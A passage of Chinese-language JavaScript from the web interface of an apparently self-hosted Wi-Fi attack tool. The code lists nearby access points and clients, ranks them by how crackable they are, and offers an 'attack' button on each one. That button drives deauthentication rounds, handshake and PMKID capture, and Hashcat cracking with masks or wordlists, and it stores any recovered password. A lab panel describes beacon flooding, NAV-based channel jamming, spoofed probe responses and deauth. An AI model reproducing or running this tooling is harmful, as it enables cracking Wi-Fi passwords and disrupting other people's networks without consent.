      + '<span>厂商 <b>' + esc(ap.vendor || '未知') + '</b></span>'
      + '<span>频道 <b>' + esc(ap.channel || '?') + '</b></span>'
      + '<span>加密 <b>' + esc(ap.auth_mode || '—') + '</b></span>'
      + '<span>最佳 <b>' + (ap.best_rssi === null || ap.best_rssi === undefined ? '—' : ap.best_rssi) + ' dBm</b></span>'
      + '<span>首次 <b>' + esc(ap.first_seen || '—') + '</b></span>'
      + '<span>最近 <b>' + esc(ap.last_seen || '—') + '</b></span>'
      + '</div>';
    html += apTopologySvg(ap, r);
    if (clients.length) {
      let rows = '';
      clients.forEach(mac => {
        const c = ap.clients[mac] || {};
        const pwr = c.last_rssi !== null && c.last_rssi !== undefined ? c.last_rssi : c.power;
        rows += '<tr><td><button class="link-btn" onclick="openDeviceDetail(\'' + esc(mac) + '\')">' + esc(mac) + '</button></td>'
          + '<td>' + deviceTypeBadge(c) + '</td>'
          + '<td>' + esc(c.vendor || '未知') + '</td>'
          + '<td>' + (pwr === null || pwr === undefined ? '—' : pwr) + ' dBm</td>'
          + '<td style="font-family:var(--font-code);font-size:10px;">' + (c.packets || 0) + '</td></tr>';
      });
      html += '<div style="margin-top:10px;font-size:12px;color:var(--text2);">当前关联客户端 (' + clients.length + ')</div>'
        + '<div style="overflow-x:auto;"><table style="min-width:620px;"><thead><tr><th>MAC</th><th>类型</th><th>厂商</th><th>信号</th><th>包数</th></tr></thead><tbody>' + rows + '</tbody></table></div>';
    } else {
      html += '<div class="detail-note" style="margin-top:10px;">这个 BSSID 当前没有关联客户端。</div>';
    }
    html += '</div>';
  });
  body.innerHTML = html;
  m.classList.add('open');
}

function renderTopology() {
  const apBtn = document.getElementById('topo-mode-ap');
  const devBtn = document.getElementById('topo-mode-device');
  apBtn.className = 'btn btn-sm ' + (topoMode === 'ap' ? 'btn-primary' : 'btn-ghost');
  devBtn.className = 'btn btn-sm ' + (topoMode === 'device' ? 'btn-primary' : 'btn-ghost');
  if (topoMode === 'ap') {
    renderAPTopology();
    return;
  }
  const devices = buildDevices(libItems);
  const multi = devices.filter(d => d.aps.length > 1).length;
  document.getElementById('lib-status').textContent = '设备 ' + devices.length + ' 台 · 跨 2 个及以上热点 ' + multi + ' 台';
  const box = document.getElementById('lib-list');
  if (!devices.length) {
    box.innerHTML = '<div class="empty-state"><div class="icon">🧭</div><div>还没有客户端记录，先扫描并等待设备发帧</div></div>';
    return;
  }
  devices.sort((a, b) => (b.aps.length - a.aps.length) || (b.last_seen > a.last_seen ? 1 : -1));
  let html = '';
  devices.forEach(d => {
    const n = d.aps.length;
    html += '<div style="background:var(--bg2);border:1px solid var(--border);border-radius:10px;padding:14px;margin-bottom:10px;">'
      + '<div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;">'
      + '<span style="font-family:var(--font-code);font-size:13px;color:var(--accent);">' + esc(d.mac) + '</span>'
      + '<span class="badge ' + (n > 1 ? 'badge-green' : 'badge-blue') + '">跨 ' + n + ' 个热点</span>'
      + (d.best_rssi !== undefined ? '<span class="badge" style="background:' + rssiBg(d.best_rssi) + ';color:' + rssiTone(d.best_rssi) + ';">最强 ' + d.best_rssi + ' dBm</span>' : '')
      + (d.vendor ? '<span style="font-size:11px;color:var(--text2);">' + esc(d.vendor) + '</span>' : '')
      + '</div>'
      + '<div style="margin-top:6px;font-size:11px;color:var(--text3);">首次 ' + esc(d.first_seen || '—')
      + ' · 最近 ' + esc(d.last_seen || '—') + ' · 记录 ' + d.seen + ' 次</div>'
      + deviceTopologySvg(d)
      + (n > 8 ? '<div style="margin-top:4px;font-size:11px;color:var(--text3);">另有 ' + (n - 8) + ' 个热点未显示</div>' : '')
      + '</div>';
  });
  box.innerHTML = html;
}

function exportLibrary() { window.location = '/api/library/export'; }

async function importLibrary(input) {
  const f = input.files[0];
  if (!f) return;
  const fd = new FormData();
  fd.append('file', f);
  const r = await fetch('/api/library/import', {method: 'POST', body: fd});
  const d = await r.json();
  document.getElementById('lib-status').textContent = d.ok ? ('导入成功，库内共 ' + d.aps + ' 个 BSSID') : ('导入失败：' + (d.error || ''));
  input.value = '';
  loadLibrary();
}

function setSort(field) {
  if (sortField === field) {
    sortDir = sortDir === 'desc' ? 'asc' : 'desc';
  } else {
    sortField = field;
    sortDir = 'desc';
  }
  // 重新渲染当前列表
  fetch('/api/scan/status').then(r => r.json()).then(data => {
    if (data.aps && data.aps.length) renderAPs(data.aps);
  });
}

function sortArrow(field) {
  if (sortField !== field) return '';
  return sortDir === 'desc' ? '↓' : '↑';
}

function getBandBadge(channel) {
  const ch = parseInt(channel) || 0;
  if (ch >= 1 && ch <= 14) return '<span class="badge" style="background:rgba(59,130,246,0.15);color:#60a5fa;font-size:10px;padding:1px 6px;">2.4G</span>';
  if (ch >= 52 && ch <= 144) return '<span class="badge" style="background:rgba(245,158,11,0.15);color:#fbbf24;font-size:10px;padding:1px 6px;">5G DFS</span>';
  if (ch >= 36) return '<span class="badge" style="background:rgba(168,85,247,0.15);color:#c084fc;font-size:10px;padding:1px 6px;">5G</span>';
  return '';
}

function signalBars(power) {
  const color = rssiTone(power);
  const level = Number(power) >= -55 ? 4 : Number(power) >= -70 ? 3 : Number(power) >= -85 ? 2 : 1;
  let html = '<div class="signal-bar">';
  for (let i = 1; i <= 4; i++) {
    html += `<span style="height:${i*4}px;background:${i <= level ? color : 'var(--border)'}"></span>`;
  }
  html += '</div>';
  return html;
}

function apCurrentRssi(ap) {
  const v = (ap.last_rssi !== undefined && ap.last_rssi !== null) ? ap.last_rssi : ap.power;
  const n = Number(v);
  return Number.isFinite(n) ? n : null;
}

function apBestRssi(ap) {
  const v = (ap.best_rssi !== undefined && ap.best_rssi !== null) ? ap.best_rssi : apCurrentRssi(ap);
  const n = Number(v);
  return Number.isFinite(n) ? n : null;
}

function apSeenAge(ts) {
  if (!ts) return null;
  const d = new Date(String(ts).trim().replace(' ', 'T'));
  if (isNaN(d.getTime())) return null;
  return Math.max(0, (Date.now() - d.getTime()) / 1000);
}

function apAgeText(sec) {
  if (sec === null) return '';
  if (sec <= 5) return '刚刚';
  if (sec < 60) return Math.round(sec) + 's 前';
  if (sec < 3600) return Math.round(sec / 60) + 'm 前';
  return Math.round(sec / 3600) + 'h 前';
}

function apLastSeenCell(ap) {
  const ts = String(ap.ap_last_seen || '').trim();
  if (!ts) return '<td style="white-space:nowrap;color:var(--text3);">—</td>';
  const age = apSeenAge(ts);
  const now = new Date();
  const today = now.getFullYear() + '-' + String(now.getMonth() + 1).padStart(2, '0') + '-' + String(now.getDate()).padStart(2, '0');
  const short = ts.length >= 19 && ts.slice(0, 10) === today ? ts.slice(11) : (ts.length >= 16 ? ts.slice(5) : ts);
  const tone = age === null ? 'var(--text3)' : (age <= 10 ? '#22c55e' : (age <= 60 ? '#fbbf24' : 'var(--text3)'));
  const ageLine = age === null ? '' : '<div style="font-size:10px;color:' + tone + ';">' + esc(apAgeText(age)) + '</div>';
  return '<td style="white-space:nowrap;" title="' + esc(ts) + '">' + ageLine
    + '<div style="font-size:10px;color:var(--text3);font-family:var(--font-code);">' + esc(short) + '</div></td>';
}

function apChannelNum(ap) {
  const n = parseInt(ap.channel, 10);
  return Number.isFinite(n) ? n : 0;
}

const AP_FILTERS = [
  {key: 'all', label: '全部', test: () => true},
  {key: 'clients', label: '有客户端', test: a => Number(a.client_count || (a.clients || []).length || 0) > 0},
  {key: 'strong', label: '强信号', test: a => { const v = apCurrentRssi(a); return v !== null && v >= -60; }},
  {key: 'open', label: '开放', test: a => { const e = String(a.privacy || '').toUpperCase(); return !e || e.includes('OPN') || e.includes('OPEN'); }},
  {key: 'tier-a0', label: 'A0 已破解', test: a => a.tier === 'A0_CRACKED'},
  {key: 'tier-a1', label: 'A1 WEP', test: a => a.tier === 'A1_WEP'},
  {key: 'tier-b1', label: 'B1 过渡', test: a => a.tier === 'B1_WPA3过渡'},
  {key: 'tier-b2', label: 'B2 TKIP', test: a => a.tier === 'B2_TKIP'},
  {key: 'tier-c1', label: 'C1 无PMF', test: a => a.tier === 'C1_仅无PMF'},
  {key: 'wps', label: 'WPS', test: a => a.wps === true},
  {key: '24g', label: '2.4G', test: a => { const c = apChannelNum(a); return c >= 1 && c <= 14; }},
  {key: '5g', label: '5G', test: a => apChannelNum(a) >= 36},
  {key: 'hidden', label: '隐藏 SSID', test: a => !String(a.essid || '').trim()},
  {key: 'stale', label: '>60s 未刷新', test: a => { const age = apSeenAge(a.ap_last_seen); return age !== null && age > 60; }},
];

function renderAPFilterBar(aps) {
  const box = document.getElementById('ap-filter-bar');
  if (!box) return;
  const list = Array.isArray(aps) ? aps : [];
  const counts = {};
  AP_FILTERS.forEach(f => { counts[f.key] = list.filter(f.test).length; });
  box.innerHTML = AP_FILTERS.map(f => {
    const active = apFilter === f.key;
    const cls = 'btn btn-sm ' + (active ? 'btn-primary' : 'btn-ghost');
    return '<button class="' + cls + '" style="padding:4px 9px;font-size:11px;" onclick="setAPFilter(\'' + f.key + '\')">'
      + f.label + ' <span style="opacity:.65;font-size:10px;">' + counts[f.key] + '</span></button>';
  }).join('');
}

function setAPFilter(key) {
  apFilter = key;
  renderAPs(lastScanAps);
}

function renderUnassociated(stations) {
  const list = [...(stations || [])].sort((a, b) => {
    const av = Number(a.power !== undefined ? a.power : a.last_rssi) || -999;
    const bv = Number(b.power !== undefined ? b.power : b.last_rssi) || -999;
    return bv - av;
  });
  const countEl = document.getElementById('unassoc-count');
  if (countEl) countEl.textContent = list.length + ' 台';
  const box = document.getElementById('unassoc-list');
  if (!box) return;
  if (!list.length) {
    box.innerHTML = '<div class="empty-state" style="padding:24px;"><div>本次扫描还没有捕获到未关联设备</div></div>';
    return;
  }
  let rows = '';
  list.forEach(s => {
    let probed = s.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const pwr = s.power !== undefined ? s.power : s.last_rssi;
    const rand = s.is_random ? ' <span class="badge badge-yellow" style="font-size:9px;">随机MAC</span>' : '';
    rows += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(s.mac) + '\')">' + esc(s.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(s) + '</td>'
      + '<td style="font-size:11px;color:var(--text2);">' + esc(s.vendor || '未知') + '</td>'
      + '<td><span class="badge" style="background:' + rssiBg(pwr) + ';color:' + rssiTone(pwr) + ';font-size:10px;">' + (pwr === null || pwr === undefined ? '—' : pwr) + ' dBm</span></td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (s.packets || 0) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(s.sta_first_seen || '—') + '</td>'
      + apLastSeenCell({ap_last_seen: s.sta_last_seen})
      + '<td style="font-size:10px;color:#fbbf24;max-width:260px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(s.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  box.innerHTML = '<div style="overflow-x:auto;"><table style="min-width:980px;"><thead><tr>'
    + '<th>设备 MAC</th><th>类型（推断）</th><th>厂商</th><th>信号</th><th>包数</th><th>首次</th><th>最近</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>' + rows + '</tbody></table></div>';
}

function renderAPs(aps) {
  const list = Array.isArray(aps) ? aps : [];
  lastScanAps = list;
  renderLabTargets();
  renderAPFilterBar(list);
  const countEl = document.getElementById('ap-count-label');
  const filterDef = AP_FILTERS.find(f => f.key === apFilter) || AP_FILTERS[0];
  const filtered = list.filter(filterDef.test);
  if (countEl) countEl.textContent = filtered.length + ' / ' + list.length + ' 个';
  if (!list.length) {
    document.getElementById('ap-list').innerHTML = '<div class="empty-state"><div class="icon">📡</div><div>未发现 AP</div></div>';
    return;
  }
  if (!filtered.length) {
    document.getElementById('ap-list').innerHTML = '<div class="empty-state"><div class="icon">📡</div><div>当前筛选「' + filterDef.label + '」下没有 AP</div></div>';
    return;
  }
  let html = '<table><thead><tr>'
    + '<th style="cursor:pointer" onclick="setSort(\'power\')">信号 ' + sortArrow('power') + '</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'essid\')">ESSID ' + sortArrow('essid') + '</th>'
    + '<th>BSSID</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'channel\')">频道 ' + sortArrow('channel') + '</th>'
    + '<th>协议</th>'
    + '<th>PMF</th>'
    + '<th>加密</th>'
    + '<th>WPS</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'client_count\')">用户 ' + sortArrow('client_count') + '</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'ap_last_seen\')">最近发现 ' + sortArrow('ap_last_seen') + '</th>'
    + '<th>操作</th></tr></thead><tbody>';
  const sorted = [...filtered].sort((a, b) => {
    let va, vb;
    if (sortField === 'power' || sortField === 'rssi') {
      va = apCurrentRssi(a); vb = apCurrentRssi(b);
      va = va === null ? -999 : va; vb = vb === null ? -999 : vb;
    } else {
      va = a[sortField]; vb = b[sortField];
      if (typeof va === 'string') { va = (va || '').toLowerCase(); vb = (vb || '').toLowerCase(); }
    }
    if (sortDir === 'asc') return va > vb ? 1 : -1;
    return va < vb ? 1 : -1;
  });
  sorted.forEach((ap, idx) => {
    const enc = ap.privacy || '';
    let badge = '<span class="badge badge-blue">' + enc + '</span>';
    if (enc.includes('WPA3')) badge = '<span class="badge badge-purple">WPA3</span>';
    else if (enc.includes('WPA2') && enc.includes('WPA')) badge = '<span class="badge badge-green">WPA2</span>';
    else if (enc.includes('WPA2')) badge = '<span class="badge badge-green">WPA2</span>';
    else if (enc.includes('WPA')) badge = '<span class="badge badge-yellow">WPA1</span>';
    else if (enc.includes('WEP')) badge = '<span class="badge badge-red">WEP</span>';
    else if (enc === 'OPN' || enc === '' || enc === 'OPEN') badge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">开放</span>';
    let wpsBadge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">未知</span>';
    if (ap.wps === true) {
      const wv = ap.wps_version ? ' v' + ap.wps_version : '';
      const wl = ap.wps_locked ? ' (锁)' : '';
      wpsBadge = '<span class="badge badge-purple" title="' + escapeHtml(ap.wps_device || '') + '">WPS' + wv + wl + '</span>';
    } else if (ap.wps === false) {
      wpsBadge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">无</span>';
    }
    const cc = ap.client_count || 0;
    const userBadge = cc > 0
      ? '<span class="badge badge-green" style="cursor:pointer" title="点击查看客户端">' + cc + '</span>'
      : '<span class="badge" style="background:var(--bg2);color:var(--text3)">0</span>';
    const curRssi = apCurrentRssi(ap);
    const bestRssi = apBestRssi(ap);
    const rssiText = curRssi === null ? '—' : curRssi;
    const peakText = (bestRssi !== null && bestRssi !== curRssi)
      ? '<span style="margin-left:5px;font-size:9px;color:var(--text3);font-weight:400;" title="本次扫描最强值">峰 ' + bestRssi + '</span>'
      : '';
    const rowId = 'ap-row-' + idx;
    const detailId = 'ap-detail-' + idx;
    html += '<tr id="' + rowId + '" style="cursor:pointer" onclick="toggleAPDetail(' + idx + ')">'
      + '<td title="当前 ' + rssiText + ' dBm / 本次最强 ' + (bestRssi === null ? '—' : bestRssi) + ' dBm">' + signalBars(curRssi) + ' <span style="color:' + rssiTone(curRssi) + ';font-size:11px;font-weight:600">' + rssiText + ' dBm</span>' + peakText + '</td>'
      + '<td style="font-weight:500">' + escapeHtml(ap.essid) + ' ' + getBandBadge(ap.channel) + '</td>'
      + '<td style="font-family:var(--font-code);font-size:12px;color:var(--text2)">' + ap.bssid + '</td>'
      + '<td>' + ap.channel + '</td>'
      + '<td>' + (ap.protocol ? '<span class="badge badge-blue" style="font-size:10px">' + escapeHtml(ap.protocol) + '</span>' : '<span style="color:var(--text3)">—</span>') + '</td>'
      + '<td>' + pmfLabel(ap.pmf || 'unknown') + '</td>'
      + '<td>' + badge + tierBadge(ap) + '</td>'
      + '<td>' + wpsBadge + '</td>'
      + '<td>' + userBadge + '</td>'
      + apLastSeenCell(ap)
      + '<td onclick="event.stopPropagation()"><button class="btn btn-sm btn-primary" onclick="selectTarget(\'' + ap.bssid + '\',' + ap.channel + ',\'' + escapeHtml(ap.essid).replace(/'/g, "\\'") + '\')">攻击</button></td>'
      + '</tr>';
    // 展开详情行
    html += '<tr id="' + detailId + '" style="display:none"><td colspan="11" style="padding:0;border:none;background:var(--bg2)">';
    if (cc > 0 && ap.clients) {
      html += '<div style="padding:12px 16px;border-left:3px solid var(--accent)">';
      html += '<div style="font-size:12px;color:var(--text2);margin-bottom:8px;font-weight:500">关联客户端 (' + cc + ')</div>';
      html += clientDetailTable(ap.clients);
    } else {
      html += '<div style="padding:12px 16px;color:var(--text3);font-size:12px">暂无关联客户端（可能是新 AP 或客户端处于休眠）</div>';
    }
    html += '</td></tr>';
  });
  html += '</tbody></table>';
  const prevScroll = window.scrollY;
  document.getElementById('ap-list').innerHTML = html;
  lastSortedBssids = sorted.map(a => a.bssid);
  // 轮询刷新会重建表格，这里恢复之前展开的客户端详情，避免点开就跳走
  if (openDetailBssid) {
    const i = lastSortedBssids.indexOf(openDetailBssid);
    const el = i >= 0 ? document.getElementById('ap-detail-' + i) : null;
    if (el) el.style.display = '';
    else openDetailBssid = null;
  }
  window.scrollTo(0, prevScroll);
}

function toggleAPDetail(idx) {
  const el = document.getElementById('ap-detail-' + idx);
  if (!el) return;
  const bssid = lastSortedBssids[idx] || '';
  const opening = el.style.display === 'none';
  el.style.display = opening ? '' : 'none';
  if (opening) openDetailBssid = bssid;
  else if (openDetailBssid === bssid) openDetailBssid = null;
}

function escapeHtml(s) {
  const d = document.createElement('div');
  d.textContent = s;
  return d.innerHTML;
}

// 页面加载时获取历史扫描记录（直接调用，script 在页面底部，DOM 已就绪）
refreshRegdomain();
refreshRadar();
setInterval(refreshRadar, 30000);
loadScanHistory();

async function resumeScanIfRunning() {
  try {
    const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
    if (d.status === 'done' && d.lab_flood && Array.isArray(d.aps) && d.aps.length) {
      renderAPs(d.aps);
      renderUnassociated(d.unassociated || []);
      setScanBand('LAB FLOOD', 'Beacon Flood 写入的伪造 AP 样本');
      document.getElementById('scan-status').className = 'status-box status-success';
      document.getElementById('scan-status').innerHTML = '最近一轮 Beacon Flood 已写入 ' + d.aps.length + ' 个伪造 AP（发送侧样本，不代表客户端一定显示）';
      return;
    }
    if (d.status !== 'scanning') return;
    isScanning = true;
    scanContinuous = !!d.continuous;
    const btn = document.getElementById('scan-btn');
    btn.textContent = '停止扫描';
    btn.className = 'btn btn-danger';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = true;
    setRegButtonDisabled(true);
    document.getElementById('scan-status').className = 'status-box status-running';
    document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> 扫描 #' + (d.scan_id || '') + ' 仍在运行，已恢复轮询；每 15 秒自动保存';
    setScanBand((d.band_label || (d.band === 'a' ? 'SCAN 5G' : d.band === 'bg' ? 'SCAN 2.4G' : 'SCAN STARTING')) + (d.band_channels ? (' · ' + d.band_channels) : ''),
                [d.band_channels, d.band_duration ? ('本段 ' + d.band_duration + ' 秒') : ''].filter(Boolean).join(' · '));
    if (scanPoller) clearInterval(scanPoller);
    scanPoller = setInterval(pollScan, 1000);
    pollScan();
  } catch (e) {}
}
resumeScanIfRunning();

async function resumeProbeIfRunning() {
  try {
    const d = await (await fetch('/api/probe/status', {cache: 'no-store'})).json();
    if (!d || d.status === 'idle' || !d.status) return;
    document.getElementById('probe-card').style.display = 'block';
    renderProbe(d);
    if (d.status === 'starting' || d.status === 'running') {
      if (probePoller) clearInterval(probePoller);
      probePoller = setInterval(pollProbe, 1000);
    } else {
      const btn = document.getElementById('probe-btn');
      if (btn) btn.disabled = false;
    }
  } catch (e) {}
}
resumeProbeIfRunning();

function selectTarget(bssid, channel, essid) {
  currentTarget = {bssid, channel, essid};
  document.getElementById('attack-target').innerHTML =
    `<span style="color:var(--text);font-weight:500">${escapeHtml(essid)}</span>
     <span style="color:var(--text2);font-family:var(--font-code);font-size:12px;margin-left:12px">${bssid}</span>
     <span class="badge badge-blue" style="margin-left:12px">CH ${channel}</span>`;
  document.getElementById('attack-btn').disabled = false;
  switchTab('attack');
  document.querySelectorAll('.tab')[1].classList.add('active');
  document.querySelectorAll('.tab')[0].classList.remove('active');
}

// ---- 攻击 ----
function onAttackModeChange() {
  const mode = document.getElementById('attack-mode').value;
  const dictMode = mode === 'dict' || mode === 'hybrid6' || mode === 'hybrid7';
  document.getElementById('dict-group').style.display = dictMode ? '' : 'none';
  document.getElementById('mask-group').style.display = (mode === 'dict') ? 'none' : '';
  if (dictMode && !document.getElementById('attack-dict').options.length) loadWordlists();
}

function applyAttackMaskPreset() {
  const sel = document.getElementById('attack-mask-preset');
  if (sel.value) document.getElementById('attack-mask').value = sel.value;
}

function collectAttackParams() {
  const mode = document.getElementById('attack-mode').value;
  return {
    mode: mode,
    mask: document.getElementById('attack-mask').value,
    charset: document.getElementById('attack-charset').value,
    dictionary: document.getElementById('attack-dict').value || '',
    workload: parseInt(document.getElementById('attack-workload').value) || 2,
    device: parseInt(document.getElementById('attack-device').value) || 2,
    force: document.getElementById('attack-force').checked,
    hash_mode: document.getElementById('attack-hashmode').value || '22000'
  };
}

async function loadWordlists() {
  const sel = document.getElementById('attack-dict');
  const cur = sel.value;
  sel.innerHTML = '<option value="">加载中...</option>';
  try {
    const r = await fetch('/api/wordlists');
    const data = await r.json();
    if (!data.ok) {
      sel.innerHTML = '<option value="">' + escapeHtml(data.error || '无法读取字典目录') + '</option>';
      return;
    }
    if (!data.files.length) {
      sel.innerHTML = '<option value="">wordlists 目录为空</option>';
      return;
    }
    sel.innerHTML = data.files.map(f =>
      `<option value="${escapeHtml(f.name)}">${escapeHtml(f.name)}（${(f.size/1048576).toFixed(1)} MB）</option>`).join('');
    if (cur) sel.value = cur;
  } catch (e) {
    sel.innerHTML = '<option value="">加载失败</option>';
  }
}

async function filterWordlist() {
  const name = document.getElementById('attack-dict').value;
  const info = document.getElementById('dict-filter-info');
  if (!name) { info.textContent = '先选择字典文件'; return; }
  const len = parseInt(document.getElementById('dict-len').value) || 8;
  const cs = document.getElementById('dict-charset').value;
  info.textContent = '预切分中...（大字典需要几十秒）';
  try {
    const r = await fetch('/api/wordlists/filter', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({name: name, length: len, charset: cs})
    });
    const data = await r.json();
    if (!data.ok) { info.textContent = '失败：' + (data.error || ''); return; }
    info.textContent = '已生成 ' + (data.count != null ? data.count + ' 条' : '过滤副本') + '，已自动切换';
    await loadWordlists();
    const base = data.path.split('/').pop();
    document.getElementById('attack-dict').value = base;
  } catch (e) {
    info.textContent = '失败：' + e;
  }
}

async function startAttack() {
  if (!currentTarget) return;
  const btn = document.getElementById('attack-btn');
  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span> 攻击中...';
  document.getElementById('attack-result').innerHTML = '';
  document.getElementById('attack-log').innerHTML = '';
  document.getElementById('attack-progress').style.display = 'none';
  document.getElementById('attack-progress-fill').style.width = '0%';

  await fetch('/api/attack/start', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(Object.assign({}, currentTarget, collectAttackParams()))
  });

  if (attackPoller) clearInterval(attackPoller);
  attackPoller = setInterval(pollAttack, 1500);
}

const STATUS_MAP = {
  'idle': ['status-idle', '等待开始'],
  'starting': ['status-running', '初始化...'],
  'scanning_clients': ['status-running', '扫描目标频道，寻找客户端...'],
  'capturing': ['status-running', '抓包中...'],
  'converting': ['status-running', '转换哈希格式...'],
  'uploading': ['status-running', '上传哈希到 Windows...'],
  'cracking': ['status-running', 'Hashcat 破解中...'],
  'success': ['status-success', '破解成功！'],
  'failed': ['status-failed', '攻击失败'],
  'exhausted': ['status-failed', '掩码未命中'],
  'error': ['status-failed', '发生错误'],
};

async function pollAttack() {
  const r = await fetch('/api/attack/status');
  const data = await r.json();

  // 状态
  let [cls, text] = STATUS_MAP[data.status] || ['status-running', data.status];
  if (data.status.startsWith('deauth_round_')) {
    cls = 'status-running';
    text = 'Deauth 攻击中（第 ' + data.status.split('_')[2] + ' 轮）...';
  }
  const sb = document.getElementById('attack-status');
  sb.className = 'status-box ' + cls;
  sb.innerHTML = (cls.includes('running') ? '<span class="spinner"></span> ' : '') + text;

  // 日志
  const logBox = document.getElementById('attack-log');
  if (data.log && data.log.length) {
    logBox.innerHTML = data.log.map(l =>
      `<div><span class="log-time">${l.substring(0,10)}</span> ${escapeHtml(l.substring(11))}</div>`
    ).join('');
    logBox.scrollTop = logBox.scrollHeight;
  }

  // 实时进度（Hashcat）
  const prog = data.progress;
  if (data.status === 'cracking') {
    document.getElementById('attack-progress').style.display = '';
    if (prog) {
      document.getElementById('attack-progress-fill').style.width = (prog.percent || 0) + '%';
      document.getElementById('attack-progress-text').textContent =
        '进度 ' + (prog.percent || 0).toFixed(2) + '%（' + prog.done + '/' + prog.total + '）'
        + (data.speed ? ' · ' + data.speed : '')
        + (data.recovered ? ' · ' + data.recovered : '');
    }
  } else if (['success', 'failed', 'exhausted', 'error'].includes(data.status)) {
    document.getElementById('attack-progress').style.display = 'none';
  }

  // 结束状态
  if (['success', 'failed', 'exhausted', 'error'].includes(data.status)) {
    clearInterval(attackPoller);
    const btn = document.getElementById('attack-btn');
    btn.disabled = false;
    btn.textContent = '重新攻击';

    if (data.status === 'success' && data.result) {
      document.getElementById('attack-result').innerHTML = `
        <div class="result-card">
          <div class="ssid">${escapeHtml(data.result.essid)}</div>
          <div style="color:var(--text2);font-size:13px;font-family:var(--font-code)">${data.result.bssid}</div>
          <div class="password">${escapeHtml(data.result.password)}</div>
          <div class="meta">已保存到「已知 WiFi」列表</div>
        </div>`;
    } else if (data.result && (data.result.error || data.result.reasons)) {
      const r = data.result;
      const d = r.diagnosis || null;
      const reasons = (r.reasons && r.reasons.length) ? r.reasons : [r.error];
      const missing = r.missing || [];
      const advice = r.advice || [];
      const rows = d ? [
        ['抓包帧数', d.packets],
        ['EAPOL 总帧', d.eapol_total],
        ['AP→客户端 (M1/M3)', d.eapol_from_ap],
        ['客户端→AP (M2/M4)', d.eapol_from_sta],
        ['关联客户端', d.station_count],
        ['PMKID', d.pmkid],
        ['可用 hc22000 哈希', d.hash_total],
      ] : [];
      const li = (x) => `<div style="color:var(--text2);font-size:13px;line-height:1.7">· ${escapeHtml(String(x))}</div>`;
      document.getElementById('attack-result').innerHTML = `
        <div class="card" style="border-color:var(--red)">
          <div style="color:var(--red);font-weight:500;margin-bottom:8px">失败原因</div>
          ${reasons.map(li).join('')}
          ${rows.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">抓包诊断</div>
            <table style="width:100%;font-size:13px;border-collapse:collapse">
              ${rows.map(([k,v]) => `<tr><td style="color:var(--text2);padding:3px 0">${k}</td><td style="text-align:right;font-family:var(--font-code)">${v}</td></tr>`).join('')}
            </table>` : ''}
          ${missing.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">EAPOL 还缺什么</div>
            ${missing.map(li).join('')}` : ''}
          ${advice.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">下一步</div>
            ${advice.map(li).join('')}` : ''}
        </div>`;
    }
  }
}

// ---- 实验室 ----
let labPoller = null;
let labMode = 'passive';
let labRunning = false;
let labAssessMode = false;
let phyPoller = null;
let phyRunning = false;

const LAB_FRAME_INFO = {
  beacon_flood: {
    name: 'Beacon Flood',
    desc: '用多个 SSID 和随机 BSSID 高速广播伪造 Beacon，制造大量不存在的 AP；默认载入 500 条公开库真实 SSID，另有 7 组小场景预设（公共热点、咖啡/快餐、机场、商场、酒店、企业、中文）。',
    target: '不需要目标 AP/STA；手动填信道和 SSID 列表。',
    effect: '预期：附近扫描器会看到大量伪造 AP；是否出现在客户端列表取决于客户端扫描策略。',
    state: '已实现',
    needs: {target: false, sta: false, ssid: false, channel: true, flood: true}
  },
  channel_assessment: {
    name: '同信道压制评估',
    desc: '先抓目标信道基线 Beacon，再用 CTS-NAV / RTS-NAV / Beacon Flood 压制，最后抓恢复段；比较目标 AP 的 Beacon 速率、丢失率和信道内唯一 BSSID 数。CTS-NAV 用 Duration 占住信道，占空比效率远高于堆 Beacon。',
    target: '可选目标 AP：选择或手填 BSSID 后判定该 AP 是否还在发 Beacon；留空只统计信道占用。',
    effect: '输出基线 / 压制中 / 恢复后的 Beacon 速率、目标 AP 丢失率、唯一 BSSID 数、NAV 覆盖率；只证明 AP Beacon 存活，客户端 Ping/吞吐需第二台 STA。',
    state: '已实现',
    needs: {target: false, sta: false, ssid: false, channel: true, flood: true, assess: true}
  },
  probe: {
    name: 'Probe Request',
    desc: '发送标准 802.11 Probe Request，主动探测周围的 AP；Probe 模式会回收 Probe Response，不建立关联。',
    target: '可不填；留空时广播探测。',
    effect: '预期：AP 返回 Probe Response；不会改变 AP 或客户端状态。',
    needs: {target: false, sta: false, ssid: true, channel: true}
  },
  probe_response: {
    name: 'Probe Response 伪造',
    desc: '伪造目标 AP 的 Probe Response，回应客户端的 Probe；可用于测试客户端是否会接受伪造 AP 信息。',
    target: '建议填目标 STA；留空时向广播地址发送。',
    effect: '预期：客户端可能把伪造响应当成目标 AP；客户端也可能校验 BSSID/SSID。'
  },
  deauth: {
    name: 'Deauth',
    desc: '以目标 AP 的 BSSID 向 STA 发送 Deauth，迫使客户端断开并尝试重连。',
    target: '建议填目标 STA；留空会广播到所有客户端。',
